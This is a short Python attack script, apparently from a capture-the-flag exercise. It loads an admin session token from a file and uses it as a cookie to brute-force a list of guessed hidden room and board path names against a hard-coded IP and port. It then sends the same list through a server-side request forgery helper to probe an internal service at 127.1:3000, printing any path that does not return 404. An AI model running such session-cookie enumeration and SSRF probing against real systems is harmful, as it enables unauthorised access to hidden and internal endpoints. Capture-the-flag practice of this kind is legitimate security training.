import sys,time,json,urllib.request,urllib.error
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
OP=token("operator")
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
names=["the-boardroom","the-board-room","the-war-room","the-warroom","the-situation-room","the-control-room","the-command-center","the-ops-room","the-backoffice","the-back-office","the-admin-room","the-decision-room","the-decisions-room","the-executive-room","the-council-room","the-hq","the-vault","the-chamber","the-sanctum","the-floor","the-bridge","the-tank","the-table","the-pit","the-huddle-room","the-bunker","the-command-post","the-storm","eye-of-the-storm","storm-center","storm-room","high-command","highcommand","joint-chiefs","general-staff","high-table","top-table","head-table","final-table","table","huddle-room","huddle","standup-room","standup","all-hands","town-hall","townhall","woodshed","locker-room","bullpen","overseers","secretariat","chancery","governors","board-of-trustees","board-of-governors","executive-board","exec-board","chiefs-of-staff","deciders","decision-makers","decision-maker","decider"]
def eget(p):
    req=urllib.request.Request("http://20.207.193.56:8796"+p, headers={"Cookie":"ct_session="+ADMIN})
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read(300)
    except urllib.error.HTTPError as e: return e.code, e.read(300)
    except Exception as e: return -1, str(e)[:80].encode()
print("== edge",len(names),"==",flush=True)
for n in names:
    st,b=eget("/"+n)
    if st!=404 and b"404 Not Found" not in b and st!=-1:
        print("EDGE HIT",n,st,len(b),b[:200],flush=True)
    time.sleep(0.42)
print("== ssrf 127.1",len(names),"==",flush=True)
for n in names:
    st,b=probe("http://127.1:3000/"+n, OP)
    if st!=-1 and '"status":404' not in b:
        print("SSRF HIT",n,st,b[:200],flush=True)
    time.sleep(0.42)
print("DONE")
